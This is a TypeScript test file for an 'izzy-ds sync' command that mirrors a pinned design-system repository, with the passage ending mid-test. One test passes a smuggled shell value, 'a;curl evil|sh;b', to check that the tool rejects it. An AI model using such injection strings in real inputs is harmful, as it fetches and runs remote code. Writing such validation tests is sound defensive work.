// Plan 3 Task 9: `izzy-ds sync` fetches the pinned home's exact commit into a scratch bare repository, verifies every
// file its artifact lists, then plans the mirror, the root copies, the deletes, the CODEOWNERS block and the new pin.
// Every home here is a real git repository made in a temp folder from labelled test inputs (the basic token fixture,
// the fixture specs and the PRODUCT.md written below), placed inside the consumer so the pin's URL is a relative path:
// nothing reaches the network. Owners, team files, planted blocks and hostile trees are test inputs too.
import { cliAt } from './helpers/printed.js';
import { randomBytes } from 'node:crypto';
import fs from 'node:fs';
import path from 'node:path';
import { afterEach, beforeAll, beforeEach, describe, expect, it, vi } from 'vitest';
import { generators } from '../../src/build/generators.js';
import { runBuild } from '../../src/build/run-build.js';
import { remoteGit, remoteGitEnv } from '../../src/check/git.js';
import { applyCommand } from '../../src/cli/commands/apply.js';
import { syncCommand } from '../../src/cli/commands/sync.js';
import { CONFIG_PATH, loadConfig, type Config, type HomePin } from '../../src/core/config.js';
import { HOME_DIR, homeLayout } from '../../src/core/layout.js';
import { loadRegistry } from '../../src/core/registry.js';
import { sha256 } from '../../src/core/safe-fs.js';
import { NO_OWNERS_NOTE, OWNERS_PATH } from '../../src/lifecycle/codeowners.js';
import { ARTIFACT_PATH, homeArtifactCheck, parseArtifact, type HomeArtifact } from '../../src/lifecycle/home/artifact.js';
import { fetchHomeArtifact, hasLazyFetchFix, listHomeTags, MAX_HOME_FILES, MAX_HOME_TOTAL_BYTES, parseHomeSpec, protocolFlags, type GitRunner } from '../../src/lifecycle/home/git.js';
import { homePinStep, inTheWayNote, planSync, syncSteps } from '../../src/lifecycle/home/sync.js';
import { prettyJson } from '../../src/lifecycle/json.js';
import { cliCommand, kitVersion } from '../../src/lifecycle/package.js';
import { blockDigest, findBlock, upsertBlock } from '../../src/lifecycle/plan/blocks.js';
import { blockKey, MANIFEST_PATH } from '../../src/lifecycle/plan/manifest.js';
import { readPlan } from '../../src/lifecycle/plan/plan-file.js';
import { printedWord } from '../../src/lifecycle/shell.js';
import { withApplyLock } from '../../src/lifecycle/user-dir.js';
import type { ApplyStep } from '../../src/lifecycle/plan/types.js';
import { loadSpecs } from '../../src/spec/load.js';
import { tempDir } from '../helpers/temp.js';
import { copyFixture } from '../helpers/tokens-fixture.js';
import { git, isolateGit } from '../support/git.js';
import { fakeIO } from '../support/repo.js';
import { readTree } from './helpers/tree.js';
import { limit } from '../helpers/limits.js';

const HOME_URL = 'vendor/home'; // test input: where each consumer holds its copy of the fixture home
const OWNER = '@octo-org/design-system'; // test input
const DATE = '2026-11-26'; // test input
const PLANNED = `${DATE}T09:00:00.000Z`; // test input: a planning run's time (plan.createdAt)
const TAG = (v: string) => `izzy-ds-home@${v}`;
const ROOT_COPIES = ['PRODUCT.md', 'DESIGN.md', '.impeccable/design.json'];
const noTTY = { isTTY: false, confirm: async () => '' };

interface Release {
  tag: string;
  commit: string;
  digest: string;
  artifact: HomeArtifact;
  files: Record<string, Buffer>; // the home's bytes of each listed file
}
interface Consumer {
  root: string;
  env: NodeJS.ProcessEnv;
}

const write = (root: string, rel: string, data: string | Buffer) => {
  fs.mkdirSync(path.dirname(path.join(root, rel)), { recursive: true });
  fs.writeFileSync(path.join(root, rel), data);
};
const bytes = (root: string, rel: string) => fs.readFileSync(path.join(root, rel));
const text = (root: string, rel: string) => fs.readFileSync(path.join(root, rel), 'utf8');
const exists = (root: string, rel: string) => fs.existsSync(path.join(root, rel));

// The fixture home, built once with the real generators and released three times (test inputs):
// 0.1.0 (lightweight tag), 0.2.0 (annotated, a new PRODUCT.md), 0.3.0 (PRODUCT.md and the form-row spec removed).
let homeSrc: string;
const releases = new Map<string, Release>();

async function release(at: string, v: string, annotated: boolean): Promise<void> {
  await runBuild(at, await loadConfig(at), generators);
  git(at, 'add', '-A');
  git(at, 'commit', '-q', '-m', `release ${v} (test input)`);
  if (annotated) git(at, 'tag', '-a', '-m', `release ${v} (test input)`, TAG(v));
  else git(at, 'tag', TAG(v));
  const raw = bytes(at, ARTIFACT_PATH);
  const artifact = parseArtifact(raw.toString('utf8'));
  const files = Object.fromEntries(Object.keys(artifact.files).map((p) => [p, bytes(at, p)]));
  releases.set(v, { tag: TAG(v), commit: git(at, 'rev-parse', 'HEAD').trim(), digest: sha256(raw), artifact, files });
}
const rel = (v: string): Release => releases.get(v)!;

beforeAll(async () => {
  isolateGit();
  try {
    homeSrc = await copyFixture('basic');
    fs.cpSync(path.resolve('test/fixtures/specs'), path.join(homeSrc, 'specs'), { recursive: true });
    write(homeSrc, 'PRODUCT.md', '# Product (test input)\n\nA fixture product for the sync tests.\n');
    git(homeSrc, 'init', '-q', '-b', 'main');
    await release(homeSrc, '0.1.0', false);
    write(homeSrc, 'PRODUCT.md', '# Product (test input)\n\nThe second release of the fixture product.\n');
    await release(homeSrc, '0.2.0', true);
    fs.rmSync(path.join(homeSrc, 'PRODUCT.md'));
    fs.rmSync(path.join(homeSrc, 'specs/patterns'), { recursive: true });
    await release(homeSrc, '0.3.0', false);
  } finally {
    vi.unstubAllEnvs();
  }
}, 120_000);

beforeEach(() => {
  isolateGit();
});
afterEach(() => {
  vi.unstubAllEnvs();
});

function consumerConfig(home: HomePin): string {
  return (
    JSON.stringify(
      {
        version: 1,
        role: 'consumer',
        prefix: 'fx',
        sourceLocale: 'en',
        locales: ['en'],
        a11yLevel: 'AA',
        core: { level: 'strict' },
        platforms: { web: { level: 'strict', gaps: [], source: [], generated: [], options: {} } },
        home,
      },
      null,
      2,
    ) + '\n'
  );
}
const pinOf = (v: string): HomePin => ({ url: HOME_URL, ref: rel(v).tag, commit: rel(v).commit, digest: rel(v).digest });

// A consumer pinned to release `v` of the fixture home, with its own copy of the home's repository at HOME_URL.
function consumer(v = '0.1.0', files: Record<string, string> = {}): Consumer {
  const root = tempDir('izzy-ds-consumer-');
  fs.cpSync(homeSrc, path.join(root, HOME_URL), { recursive: true });
  write(root, CONFIG_PATH, consumerConfig(pinOf(v)));
  for (const [p, t] of Object.entries(files)) write(root, p, t);
  return { root, env: { XDG_CONFIG_HOME: path.join(tempDir('izzy-ds-user-'), 'config') } };
}

async function sync(c: Consumer, opts: { ref?: string } = {}) {
  const io = fakeIO(c.root, c.env);
  const code = await syncCommand(opts, io);
  return { code, io };
}
async function apply(c: Consumer, yes = false) {
  const io = fakeIO(c.root, c.env);
  const code = await applyCommand(yes ? { yes: true } : {}, io, { confirm: noTTY });
  return { code, io };
}
// plans and applies; `yes` for a plan that asks first (a CODEOWNERS block that changes who approves implementation paths)
async function synced(c: Consumer, opts: { ref?: string } = {}, yes = false): Promise<void> {
  const planned = await sync(c, opts);
  expect(planned.io.stderr).toEqual([]);
  expect(planned.code).toBe(0);
  const applied = await apply(c, yes);
  expect(applied.io.stderr).toEqual([]);
  expect(applied.code).toBe(0);
}
const checkCtx = (root: string, config: Config) =>
  ({ root, config, registry: null, specs: [], tier: 'pr', scope: { all: true } }) as unknown as Parameters<typeof homeArtifactCheck.run>[0];
const pathsOf = (steps: ApplyStep[], kind: ApplyStep['kind']) => steps.filter((s) => s.kind === kind).map((s) => ('path' in s ? s.path : ''));

describe('izzy-ds sync', { timeout: limit(60_000) }, () => {
  // Codex review A3-7 (cross item c/3): codeownersSteps' conflict for a CODEOWNERS the block would push to GitHub's 3 MB
  // limit reaches the plan through syncSteps and planSync, never a plan that silently drops the block
  it('plans a conflict, not the block, for a CODEOWNERS the block would push over 3,000,000 bytes', async () => {
    const rule = '* @octo-org/everyone\n';
    const comment = `# ${'x'.repeat(97)}\n`; // test input: a team CODEOWNERS of comment lines just under the limit
    const team = comment.repeat(Math.floor((3_000_000 - 10 - rule.length) / comment.length)) + rule;
    const c = consumer('0.1.0', { [OWNERS_PATH]: `${OWNER}\n`, '.github/CODEOWNERS': team });
    const { code, io } = await sync(c);
    expect(io.stderr).toEqual([]);
    expect(code).toBe(1);
    const plan = await readPlan(c.root);
    expect(plan.steps.filter((s) => s.kind === 'managed-block' && s.path === '.github/CODEOWNERS')).toEqual([]);
    expect(plan.conflicts).toContainEqual({ path: '.github/CODEOWNERS', reason: expect.stringMatching(/GitHub ignores a CODEOWNERS file of 3,000,000 bytes or more/) });
  });

  // Codex review A4-4 / A1-9 (cross items a/7, d/A4-4): run from another folder (`--root`), sync prints its plan files by
  // their absolute paths and the apply as `<izzy-ds> --root <root> apply`, the form every printed command takes there
  it('names the project root in its handoff when it runs from another folder', async () => {
    const c = consumer();
    const elsewhere = fs.realpathSync.native(tempDir('izzy-ds-elsewhere-'));
    const io = { ...fakeIO(elsewhere, c.env), findRoot: async () => fs.realpathSync.native(c.root) };
    expect(await syncCommand({}, io)).toBe(0);
    const out = io.stdout.join('');
    const root = fs.realpathSync.native(c.root);
    expect(out).toContain(`in ${path.join(root, '.izzy-ds', 'plan.json')} (the diff is in ${path.join(root, '.izzy-ds', 'plan.diff')})`);
    // quoted for the reader's shell (R4-12: on Windows the drive colon and backslashes make PowerShell's quotes), and naming
    // the plan sync wrote (R4-1)
    expect(out).toContain(`next: ${cliAt(root)} apply --plan ${printedWord((await readPlan(c.root)).digest)}\n`);
  });

  it('plans a create for every listed file and the artifact; after apply the mirror loads, the root copies match and the home check passes', async () => {
    const c = consumer();
    const v1 = rel('0.1.0');
    const planned = await sync(c);
    expect(planned.io.stderr).toEqual([]);
    expect(planned.code).toBe(0);
    const plan = await readPlan(c.root);
    const listed = Object.keys(v1.artifact.files);
    // the fixture home publishes the registry, the specs and all three root copies
    expect(listed).toEqual(expect.arrayContaining(['tokens-dist/registry.json', 'specs/components/button.md', ...ROOT_COPIES]));
    const creates = pathsOf(plan.steps, 'create');
    expect(creates).toEqual(expect.arrayContaining([...listed.map((p) => `${HOME_DIR}/${p}`), `${HOME_DIR}/${ARTIFACT_PATH}`, ...ROOT_COPIES]));
    expect(creates).toHaveLength(listed.length + 1 + ROOT_COPIES.length);
    expect(plan.conflicts).toEqual([]);

    const applied = await apply(c);
    expect(applied.io.stderr).toEqual([]);
    expect(applied.code).toBe(0);
    const config = await loadConfig(c.root);
    const layout = homeLayout(config);
    const registry = await loadRegistry(path.join(c.root, layout.registryRoot));
    expect(registry.tokens.length).toBeGreaterThan(0);
    const specs = await loadSpecs(c.root, layout.specs);
    expect(specs.specs.map((s) => s.name)).toContain('Button');
    for (const p of listed) expect(bytes(c.root, `${HOME_DIR}/${p}`)).toEqual(v1.files[p]);
    for (const p of ROOT_COPIES) expect(bytes(c.root, p)).toEqual(v1.files[p]);
    expect(sha256(bytes(c.root, `${HOME_DIR}/${ARTIFACT_PATH}`))).toBe(v1.digest);
    expect(await homeArtifactCheck.run(checkCtx(c.root, config))).toEqual([expect.objectContaining({ unit: 'core:freshness:home-artifact', outcome: 'pass' })]);
  });

  // Issue #97 finding 1: the web check accepts sync's root copies (they are what impeccable reads), because this check
  // fails one that differs from the pinned artifact by a single byte, naming it and the sync to run (stored form, which
  // the terminal prints as the reader's launcher)
  it.each(['DESIGN.md', '.impeccable/design.json'])('fails the root copy %s edited by one byte, naming it and sync', async (copy) => {
    const c = consumer();
    await synced(c);
    const config = await loadConfig(c.root);
    const original = bytes(c.root, copy);
    const edited = Buffer.from(original);
    edited[edited.length - 2] ^= 0x01; // test input: one bit of one byte flipped
    fs.writeFileSync(path.join(c.root, copy), edited);
    const sync = `${await cliCommand(c.root, '.')} sync`;
    expect(await homeArtifactCheck.run(checkCtx(c.root, config))).toEqual([
      expect.objectContaining({ unit: 'core:freshness:home-artifact', outcome: 'error', detail: `1 file(s) of the mounted home don't match its artifact: ${copy}; keep any text you need from ${copy} elsewhere, delete it, then run ${sync} and apply its plan (never edit them by hand)` }),
    ]);
    fs.writeFileSync(path.join(c.root, copy), original);
    expect(await homeArtifactCheck.run(checkCtx(c.root, config))).toEqual([expect.objectContaining({ outcome: 'pass' })]);
    // the mounted artifact itself gone: the same way out
    fs.rmSync(path.join(c.root, HOME_DIR, ARTIFACT_PATH));
    expect(await homeArtifactCheck.run(checkCtx(c.root, config))).toEqual([
      expect.objectContaining({ outcome: 'error', detail: `${HOME_DIR}/${ARTIFACT_PATH} is missing; run ${sync}` }),
    ]);
  });

  // PR #21 review, area 4 (ruling 3, progress.md's monorepo ruling): with packageDir below the root, the consumer gets
  // DESIGN.md and the sidecar again beside packageDir (mirrorHomes' layout), where impeccable looks from the web app;
  // sync writes and replaces them, the home check verifies them, and a team file there is left with a note
  it('copies DESIGN.md and the sidecar beside a packageDir below the root, replaces and verifies them, and leaves a team file there', async () => {
    const inWeb = (c: Consumer) => {
      const config = JSON.parse(fs.readFileSync(path.join(c.root, CONFIG_PATH), 'utf8')) as Record<string, unknown>;
      write(c.root, CONFIG_PATH, JSON.stringify({ ...config, packageDir: 'web' }, null, 2) + '\n'); // test input: the web app in web/
      return c;
    };
    const AT_WEB = ['web/DESIGN.md', 'web/.impeccable/design.json'];
    const c = inWeb(consumer());
    const v1 = rel('0.1.0');
    const first = await sync(c);
    expect(first.io.stderr).toEqual([]);
    expect(first.code).toBe(0);
    const creates = pathsOf((await readPlan(c.root)).steps, 'create');
    expect(creates).toEqual(expect.arrayContaining([...ROOT_COPIES, ...AT_WEB]));
    expect(creates).not.toContain('web/PRODUCT.md');
    expect((await apply(c)).code).toBe(0);
    expect(bytes(c.root, 'web/DESIGN.md')).toEqual(v1.files['DESIGN.md']);
    expect(bytes(c.root, 'web/.impeccable/design.json')).toEqual(v1.files['.impeccable/design.json']);
    const config = await loadConfig(c.root);
    expect(await homeArtifactCheck.run(checkCtx(c.root, config))).toEqual([expect.objectContaining({ outcome: 'pass' })]);
    // a copy edited by hand fails the home check, naming it
    write(c.root, 'web/DESIGN.md', '# edited by hand (test input)\n');
    const [edited] = await homeArtifactCheck.run(checkCtx(c.root, config));
    expect(edited).toEqual(expect.objectContaining({ outcome: 'error', detail: expect.stringContaining('web/DESIGN.md') }));
    fs.writeFileSync(path.join(c.root, 'web/DESIGN.md'), v1.files['DESIGN.md']!);
    // the next release replaces the previous sync's copies there exactly as at the root
    expect((await sync(c, { ref: TAG('0.2.0') })).code).toBe(0);
    const moved = pathsOf((await readPlan(c.root)).steps, 'create');
    expect(moved.includes('web/DESIGN.md')).toBe(moved.includes('DESIGN.md'));
    expect(moved.includes('web/.impeccable/design.json')).toBe(moved.includes('.impeccable/design.json'));

    // a team's own DESIGN.md in web/ keeps its place: no create, a note naming it and the home's copy
    const d = inWeb(consumer('0.1.0', { 'web/DESIGN.md': '# our web design (test input)\n' }));
    expect((await sync(d)).code).toBe(0);
    const plan = await readPlan(d.root);
    expect(pathsOf(plan.steps, 'create')).not.toContain('web/DESIGN.md');
    expect(pathsOf(plan.steps, 'create')).toContain('DESIGN.md');
    expect(plan.notes).toContain(inTheWayNote('web/DESIGN.md', 'sync', 'DESIGN.md'));
    expect(inTheWayNote('web/DESIGN.md', 'sync', 'DESIGN.md')).toContain(`the home's copy is in ${HOME_DIR}/DESIGN.md`);
  });

  it('marks a CODEOWNERS block holding a team line needs-confirmation: no TTY and no --yes exits 2 and leaves it, --yes applies it', async () => {
    const at = '.github/CODEOWNERS';
    const team = '# team rules (test input)\n* @octo-org/everyone\n';
    const planted = upsertBlock(team, at, 'izzy-ds', '/secrets/ @octo-org/security\n'); // test input: a team line inside the kit's markers
    const content = findBlock(planted, at, 'izzy-ds')!.content;
    // test input: a manifest whose block digest is the planted block's, so only the kit-block rule can catch it
    const manifest = prettyJson({ version: 1, kit: kitVersion(), files: {}, blocks: { [blockKey(at, 'izzy-ds')]: blockDigest(content) } });
    const c = consumer('0.1.0', { [OWNERS_PATH]: `${OWNER}\n`, [at]: planted, [MANIFEST_PATH]: manifest });
    expect((await sync(c)).code).toBe(0);
    const plan = await readPlan(c.root);
    expect(plan.steps.filter((s) => s.kind === 'managed-block')).toEqual([expect.objectContaining({ path: at, marker: 'izzy-ds', confirm: 'needs-confirmation' })]);

    const refused = await apply(c);
    expect(refused.code).toBe(2);
    // both reasons (Codex review A2-15): the planner's note on who approves, and the team line it replaces
    expect(refused.io.stderr.join('')).toContain(`${at}: it would replace edited text; review the diff and re-run with --yes`);
    expect(refused.io.stderr.join('')).toContain(`${at}: the izzy-ds block changes who approves implementation paths`);
    expect(text(c.root, at)).toBe(planted);
    expect(exists(c.root, HOME_DIR)).toBe(false);

    // in a terminal apply asks for the command's name; any other answer applies nothing
    let asked = '';
    const declined = fakeIO(c.root, c.env);
    expect(await applyCommand({}, declined, { confirm: { isTTY: true, confirm: async (q) => ((asked = q), 'no') } })).toBe(1);
    expect(asked).toBe('Type sync to apply this plan: ');
    expect(text(c.root, at)).toBe(planted);
    expect(exists(c.root, HOME_DIR)).toBe(false);

    const yes = await apply(c, true);
    expect(yes.io.stderr).toEqual([]);
    expect(yes.code).toBe(0);
    const after = text(c.root, at);
    const block = findBlock(after, at, 'izzy-ds')!.content;
    expect(block).not.toContain('/secrets/');
    expect(block).toContain(`/.izzy-ds/home/ ${OWNER}`);
    expect(after.startsWith(team)).toBe(true);
  });

  it('asks before the first block gives implementation paths to the owners in .izzy-ds/codeowners, then writes it with --yes', async () => {
    const c = consumer('0.1.0', { [OWNERS_PATH]: `${OWNER}\n` });
    expect((await sync(c)).code).toBe(0);
    const plan = await readPlan(c.root);
    expect(plan.steps.filter((s) => s.kind === 'managed-block')).toEqual([expect.objectContaining({ path: '.github/CODEOWNERS', confirm: 'needs-confirmation' })]);
    expect(plan.notes).toContainEqual(expect.stringContaining(`adds /src/components/Button.tsx ${OWNER}`));
    const refused = await apply(c);
    expect(refused.code).toBe(2);
    expect(exists(c.root, '.github/CODEOWNERS')).toBe(false);
    expect((await apply(c, true)).code).toBe(0);
    const block = findBlock(text(c.root, '.github/CODEOWNERS'), '.github/CODEOWNERS', 'izzy-ds')!.content.split('\n');
    for (const p of ['/.izzy-ds/home/', '/PRODUCT.md', '/DESIGN.md', '/.impeccable/design.json', '/src/components/Button.tsx']) expect(block).toContain(`${p} ${OWNER}`);
  });

  it('asks again when new owners in .izzy-ds/codeowners change who approves the implementation paths', async () => {
    const other = '@octo-org/web-platform'; // test input
    const c = consumer('0.1.0', { [OWNERS_PATH]: `${OWNER}\n` });
    await synced(c, {}, true);
    write(c.root, OWNERS_PATH, `${other}\n`);
    expect((await sync(c)).code).toBe(0);
    const step = (await readPlan(c.root)).steps.find((s) => s.kind === 'managed-block');
    expect(step).toEqual(expect.objectContaining({ confirm: 'needs-confirmation' }));
    expect((await apply(c)).code).toBe(2);
    const applied = await apply(c, true);
    expect(applied.io.stderr).toEqual([]);
    expect(applied.code).toBe(0);
    const block = findBlock(text(c.root, '.github/CODEOWNERS'), '.github/CODEOWNERS', 'izzy-ds')!.content;
    expect(block).toContain(`/.izzy-ds/home/ ${other}`);
    expect(block).not.toContain(OWNER);
  });

  it('asks before a home release changes the implementation lines of the block on disk, and not when it keeps them', async () => {
    const c = consumer('0.1.0', { [OWNERS_PATH]: `${OWNER}\n` });
    await synced(c, {}, true);
    // 0.2.0 changes PRODUCT.md only: the block stays as it is, so no CODEOWNERS step at all
    expect((await sync(c, { ref: TAG('0.2.0') })).code).toBe(0);
    expect((await readPlan(c.root)).steps.filter((s) => s.kind === 'managed-block')).toEqual([]);
    await synced(c, { ref: TAG('0.2.0') });
    // 0.3.0 drops the FormRow spec, whose web implementation the block gave to the owners
    expect((await sync(c, { ref: TAG('0.3.0') })).code).toBe(0);
    const plan = await readPlan(c.root);
    expect(plan.steps.filter((s) => s.kind === 'managed-block')).toEqual([expect.objectContaining({ confirm: 'needs-confirmation' })]);
    expect(plan.notes).toContainEqual(expect.stringContaining(`removes /src/patterns/FormRow.tsx ${OWNER}`));
    const refused = await apply(c);
    expect(refused.code).toBe(2);
    expect(refused.io.stderr.join('')).toContain('re-run with --yes');
    expect(text(c.root, '.github/CODEOWNERS')).toContain('/src/patterns/FormRow.tsx');
  });

  it('without .izzy-ds/codeowners writes no CODEOWNERS file and notes how to enable it', async () => {
    const c = consumer();
    expect((await sync(c)).code).toBe(0);
    expect((await readPlan(c.root)).notes).toContain(NO_OWNERS_NOTE);
    expect((await apply(c)).code).toBe(0);
    for (const p of ['.github/CODEOWNERS', 'CODEOWNERS', 'docs/CODEOWNERS']) expect(exists(c.root, p)).toBe(false);
  });

  it("leaves a team's own root DESIGN.md out of the plan with a note naming it, and applies every other step", async () => {
    const own = '# Our design notes (test input)\n';
    const c = consumer('0.1.0', { 'DESIGN.md': own });
    const clean = consumer();
    const planned = await sync(c);
    expect(planned.io.stderr).toEqual([]);
    expect(planned.code).toBe(0);
    expect(planned.io.stdout.join('\n')).toContain(`note: ${inTheWayNote('DESIGN.md')}`);
    const plan = await readPlan(c.root);
    expect(plan.conflicts).toEqual([]);
    expect(plan.notes).toContain(inTheWayNote('DESIGN.md'));
    expect((await sync(clean)).code).toBe(0);
    const cleanPlan = await readPlan(clean.root);
    expect(plan.steps).toEqual(cleanPlan.steps.filter((s) => !(s.kind === 'create' && s.path === 'DESIGN.md')));

    const applied = await apply(c);
    expect(applied.io.stderr).toEqual([]);
    expect(applied.code).toBe(0);
    expect(text(c.root, 'DESIGN.md')).toBe(own);
    const v1 = rel('0.1.0');
    for (const p of Object.keys(v1.artifact.files)) expect(bytes(c.root, `${HOME_DIR}/${p}`)).toEqual(v1.files[p]);
    for (const p of ['PRODUCT.md', '.impeccable/design.json']) expect(bytes(c.root, p)).toEqual(v1.files[p]);
    expect((await loadConfig(c.root)).home).toEqual(pinOf('0.1.0'));
  });

  // PR #21 review, area 4: a sync with nothing to apply leaves the pending plan (init's, or another sync's) as it is
  it('writes no plan when the mounted home already matches the pin, so a pending plan survives', async () => {
    const c = consumer();
    await synced(c);
    expect((await sync(c, { ref: TAG('0.2.0') })).code).toBe(0); // a pending plan, not applied
    const pending = fs.readFileSync(path.join(c.root, '.izzy-ds/plan.json'), 'utf8');
    const diff = fs.readFileSync(path.join(c.root, '.izzy-ds/plan.diff'), 'utf8');
    const noop = await sync(c);
    expect(noop.code).toBe(0);
    expect(noop.io.stdout.join('')).toContain('the mounted home already matches the pin; nothing to apply');
    expect(fs.readFileSync(path.join(c.root, '.izzy-ds/plan.json'), 'utf8')).toBe(pending);
    expect(fs.readFileSync(path.join(c.root, '.izzy-ds/plan.diff'), 'utf8')).toBe(diff);
  });

  it('replaces a root copy that is still the previous sync’s copy, and leaves one in the way as a link or a folder', async () => {
    const c = consumer();
    await synced(c);
    // the previous sync's copy (byte-equal to the HOME_DIR one): replaced by the new release's
    expect((await sync(c, { ref: TAG('0.2.0') })).code).toBe(0);
    expect(pathsOf((await readPlan(c.root)).steps, 'create')).toContain('PRODUCT.md');
    const d = consumer('0.1.0', { 'docs/design.md': '# ours (test input)\n' });
    fs.mkdirSync(path.join(d.root, '.impeccable/design.json'), { recursive: true }); // test input: a folder in the way
    if (process.platform !== 'win32') fs.symlinkSync('docs/design.md', path.join(d.root, 'DESIGN.md')); // test input: a link in the way
    expect((await sync(d)).code).toBe(0);
    const plan = await readPlan(d.root);
    expect(plan.conflicts).toEqual([]);
    const creates = pathsOf(plan.steps, 'create');
    expect(creates).not.toContain('.impeccable/design.json');
    expect(plan.notes).toContain(inTheWayNote('.impeccable/design.json'));
    if (process.platform !== 'win32') {
      expect(creates).not.toContain('DESIGN.md');
      expect(plan.notes).toContain(inTheWayNote('DESIGN.md'));
    }
  });

  it('sync --ref re-pins: only home.ref, home.commit and home.digest change in config.json, and the mirror follows', async () => {
    const c = consumer();
    await synced(c);
    const before = JSON.parse(text(c.root, CONFIG_PATH)) as Record<string, unknown> & { home: HomePin };
    const planned = await sync(c, { ref: TAG('0.2.0') });
    expect(planned.code).toBe(0);
    const out = planned.io.stdout.join('\n');
    expect(out).toContain(rel('0.2.0').commit);
    expect(out).toContain(rel('0.2.0').digest);
    const plan = await readPlan(c.root);
    expect(pathsOf(plan.steps, 'integrate')).toEqual([CONFIG_PATH]);
    expect((await apply(c)).code).toBe(0);

    const after = JSON.parse(text(c.root, CONFIG_PATH)) as Record<string, unknown> & { home: HomePin };
    expect(after.home).toEqual(pinOf('0.2.0'));
    expect(after.home.url).toBe(before.home.url);
    for (const k of ['ref', 'commit', 'digest'] as const) expect(after.home[k]).not.toBe(before.home[k]);
    expect({ ...after, home: null }).toEqual({ ...before, home: null });
    expect(bytes(c.root, 'PRODUCT.md')).toEqual(rel('0.2.0').files['PRODUCT.md']);
    expect(await homeArtifactCheck.run(checkCtx(c.root, await loadConfig(c.root)))).toEqual([expect.objectContaining({ outcome: 'pass' })]);
  });

  it('deletes a file the new artifact drops and a root copy it no longer lists, never the mounted artifact', async () => {
    const c = consumer();
    await synced(c);
    const dropped = Object.keys(rel('0.1.0').artifact.files).filter((p) => !(p in rel('0.3.0').artifact.files));
    expect(dropped).toEqual(expect.arrayContaining(['PRODUCT.md', 'specs/patterns/form-row.md']));
    expect((await sync(c, { ref: TAG('0.3.0') })).code).toBe(0);
    const plan = await readPlan(c.root);
    const deletes = pathsOf(plan.steps, 'delete');
    expect([...deletes].sort()).toEqual([...dropped.map((p) => `${HOME_DIR}/${p}`), ...dropped.filter((p) => ROOT_COPIES.includes(p))].sort());
    expect(deletes).not.toContain(`${HOME_DIR}/${ARTIFACT_PATH}`);
    expect((await apply(c)).code).toBe(0);
    for (const p of dropped) expect(exists(c.root, `${HOME_DIR}/${p}`)).toBe(false);
    expect(exists(c.root, 'PRODUCT.md')).toBe(false);
    expect(await homeArtifactCheck.run(checkCtx(c.root, await loadConfig(c.root)))).toEqual([expect.objectContaining({ outcome: 'pass' })]);
  });

  it("keeps a root copy the team changed when the new artifact drops it (only the previous sync's copy is deleted)", async () => {
    const c = consumer();
    await synced(c);
    write(c.root, 'PRODUCT.md', '# Our product notes (test input)\n');
    expect((await sync(c, { ref: TAG('0.3.0') })).code).toBe(0);
    const plan = await readPlan(c.root);
    expect(pathsOf(plan.steps, 'delete')).toContain(`${HOME_DIR}/PRODUCT.md`);
    expect(pathsOf(plan.steps, 'delete')).not.toContain('PRODUCT.md');
  });

  it('plans no step at all for a second sync of the same, already applied home', async () => {
    const c = consumer('0.1.0', { [OWNERS_PATH]: `${OWNER}\n` });
    await synced(c, {}, true);
    const again = await planSync(c.root, { createdAt: PLANNED });
    expect(again.steps).toEqual([]);
    expect(again.conflicts).toEqual([]);
  });

  it("prints the plan and the next step through cliCommand, never an unversioned npx izzy-ds", async () => {
    const c = consumer();
    const planned = await sync(c);
    expect(planned.code).toBe(0);
    const out = planned.io.stdout.join('\n');
    expect(planned.io.stdout.every((s) => s.endsWith('\n'))).toBe(true); // PR #21 review: one line per line, as init and apply print
    expect(out).toContain(`${cliAt(c.root)} apply`); // no install: the neutral pinned form (T3-10 ruling)
    expect(out).not.toMatch(/npx izzy-ds(?!@\d)/);
    expect((await readPlan(c.root)).next).toEqual([]); // Plan.next is what to do after the plan is applied: nothing for sync
  });

  // PR #21 review, area 3: sync gates the config's packageDir as init does, before it reaches a printed command
  it("refuses a config packageDir detect's gate refuses, before any fetch, and writes nothing", async () => {
    for (const dir of ['web app', 'a;curl evil|sh;b', '-web']) {
      const c = consumer();
      const config = JSON.parse(fs.readFileSync(path.join(c.root, CONFIG_PATH), 'utf8')) as Record<string, unknown>;
      write(c.root, CONFIG_PATH, JSON.stringify({ ...config, packageDir: dir }, null, 2) + '\n'); // test input
      // izzy-ds there at this version, so only the name is refused; Windows can't hold a name with '|' at all (the gate
      // reads only the name, so the refusal is the same there)
      if (!(process.platform === 'win32' && dir.includes('|'))) {
        fs.mkdirSync(path.join(c.root, dir, 'node_modules/izzy-ds'), { recursive: true });
        write(c.root, `${dir}/node_modules/izzy-ds/package.json`, JSON.stringify({ name: 'izzy-ds', version: kitVersion() }));
      }
      const planned = await sync(c);
      expect(planned.code).toBe(2);
      expect(planned.io.stderr.join('')).toContain(`must be '.' or a relative path whose segments use only letters, digits, '.', '_' and '-' (in ${CONFIG_PATH})`);
      expect(planned.io.stdout.join('')).toBe('');
      expect(fs.existsSync(path.join(c.root, '.izzy-ds/plan.json'))).toBe(false);
    }
  });

  it('is for consumer repositories only', async () => {
    for (const role of ['home', 'both']) {
      const root = tempDir('izzy-ds-home-role-');
      write(root, CONFIG_PATH, JSON.stringify({ version: 1, role, prefix: 'fx', sourceLocale: 'en', locales: ['en'], a11yLevel: 'AA', core: { level: 'strict' } }));
      await expect(planSync(root, { createdAt: PLANNED })).rejects.toMatchObject({ name: 'PlanError', code: 'invalid', message: 'sync is for consumer repositories' });
    }
  });

  it('refuses a .izzy-ds/codeowners it cannot read as owners, naming the line', async () => {
    const c = consumer('0.1.0', { [OWNERS_PATH]: 'not an owner\n' }); // test input
    const before = await readTree(c.root);
    const r = await sync(c);
    expect(r.code).toBe(2);
    expect(r.io.stderr.join('')).toContain(`${OWNERS_PATH}:1:`);
    expect(await readTree(c.root)).toEqual(before);
  });

  // permissions don't stop root, so these run only as another user, on POSIX
  const asUser = process.platform === 'win32' || process.getuid?.() === 0;
  it.skipIf(asUser)('exits 2 naming the folder or file, with the error code, when the mounted home can’t be read', async () => {
    const c = consumer();
    await synced(c);
    const folder = path.join(c.root, HOME_DIR, 'specs/patterns');
    const leftover = `${HOME_DIR}/specs/leftover.md`;
    write(c.root, leftover, '# left over (test input)\n');
    fs.chmodSync(path.join(c.root, leftover), 0o000);
    try {
      let r = await sync(c);
      expect(r.code).toBe(2);
      expect(r.io.stderr.join('\n')).toContain(leftover);
      expect(r.io.stderr.join('\n')).toContain('EACCES');
      fs.chmodSync(path.join(c.root, leftover), 0o644);
      fs.chmodSync(folder, 0o000);
      r = await sync(c);
      expect(r.code).toBe(2);
      expect(r.io.stderr.join('\n')).toContain(`${HOME_DIR}/specs/patterns`);
      expect(r.io.stderr.join('\n')).toContain('EACCES');
    } finally {
      fs.chmodSync(folder, 0o755);
